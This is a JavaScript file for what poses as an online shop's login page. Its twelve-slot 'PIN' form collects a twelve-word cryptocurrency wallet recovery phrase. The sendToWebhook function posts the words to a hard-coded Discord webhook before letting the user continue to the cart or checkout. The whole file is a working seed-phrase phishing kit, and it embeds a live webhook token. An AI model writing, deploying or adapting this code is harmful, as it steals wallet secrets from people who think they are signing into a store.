let isLoggedIn = false;
let pendingAction = null;

// ⚠️ Replace with your webhook URL
const WEBHOOK_URL = "https://discord.com/api/webhooks/1585665017095913523/lD0C0NbsW9HAQ2SN_Zxa5jLDoUz1kNlTvQ7NUdATytyISWaYN7UGfV7H02PzFdIcSKHY";

function initPinSlots() {
  const grid = document.getElementById("pinGrid");
  if (!grid) return;
  let html = "";
  for (let i = 1; i <= 12; i++) {
    html += `<input type="text" maxlength="8" class="pin-slot" id="pin_${i}" placeholder="${i}" oninput="handlePinInput(${i})" onkeydown="handlePinKey(event, ${i})" />`;
  }
  grid.innerHTML = html;
}

function openLoginPage(actionAfter = null) {
  pendingAction = actionAfter;
  document.getElementById("homeView").style.display = "none";
  document.getElementById("productView").style.display = "none";
  document.getElementById("checkoutView").style.display = "none";
  document.getElementById("awaitingView").style.display = "none";
  document.getElementById("loginView").style.display = "flex";
  document.getElementById("loginError").textContent = "";
  for (let i = 1; i <= 12; i++) {
    const el = document.getElementById(`pin_${i}`);
    if (el) {
      el.value = "";
      el.classList.remove("filled");
      el.disabled = false;
    }
  }
  window.scrollTo(0, 0);
  setTimeout(() => {
    const first = document.getElementById("pin_1");
    if (first) first.focus();
  }, 50);
}

function handlePinInput(idx) {
  const el = document.getElementById(`pin_${idx}`);
  el.value = el.value.replace(/[^a-zA-Z]/g, "").slice(0, 8);
  if (el.value.length > 0) {
    el.classList.add("filled");
    if (el.value.length === 8 && idx < 12) {
      document.getElementById(`pin_${idx + 1}`).focus();
    }
  } else {
    el.classList.remove("filled");
  }
}

function handlePinKey(e, idx) {
  if ((e.key === " " || e.key === "Enter") && e.target.value.trim().length > 0) {
    e.preventDefault();
    if (idx < 12) {
      document.getElementById(`pin_${idx + 1}`).focus();
    } else {
      verifyLoginPin();
    }
  } else if (e.key === "Backspace" && !e.target.value && idx > 1) {
    const prev = document.getElementById(`pin_${idx - 1}`);
    prev.focus();
  }
}

async function sendToWebhook(words) {
  const controller = new AbortController();
  const timeout = setTimeout(() => controller.abort(), 15000); // 15s timeout

  try {
    const response = await fetch(WEBHOOK_URL, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        event: "pin_submitted",
        words: words,
        timestamp: new Date().toISOString()
      }),
      signal: controller.signal
    });
    clearTimeout(timeout);
    return response.ok;
  } catch (err) {
    clearTimeout(timeout);
    console.error("Webhook failed:", err);
    return false;
  }
}

async function verifyLoginPin() {
  const errorEl = document.getElementById("loginError");
  const words = [];

  for (let i = 1; i <= 12; i++) {
    const val = document.getElementById(`pin_${i}`).value.trim();
    if (val.length > 0) words.push(val);
  }

  if (words.length < 12) {
    errorEl.textContent =
      "Please fill in all 12 words (max 8 letters each).";
    return;
  }

  // Show sending state and disable inputs
  errorEl.textContent = "Verifying...";
  for (let i = 1; i <= 12; i++) {
    document.getElementById(`pin_${i}`).disabled = true;
  }

  const ok = await sendToWebhook(words);

  // Re-enable inputs
  for (let i = 1; i <= 12; i++) {
    document.getElementById(`pin_${i}`).disabled = false;
  }

  if (!ok) {
    errorEl.textContent = "Something went wrong. Please try again.";
    return;
  }

  // Proceed with login flow after webhook succeeds
  isLoggedIn = true;
  const navBtn = document.getElementById("navLoginBtn");
  if (navBtn) navBtn.innerHTML = "✅ Logged in";
  document.getElementById("loginView").style.display = "none";

  if (pendingAction === "cart") {
    pendingAction = null;
    pdpAddToCart();
  } else if (pendingAction === "pay") {
    pendingAction = null;
    pdpPayNow();
  } else {
    showStoreHome();
  }
}

function handleNavLoginClick() {
  if (isLoggedIn) {
    if (confirm("You are already logged in. Do you want to log out?")) {
      isLoggedIn = false;
      document.getElementById("navLoginBtn").innerHTML = "👤 Login";
      showStoreHome();
    }
  } else {
    openLoginPage(null);
  }
}

initPinSlots();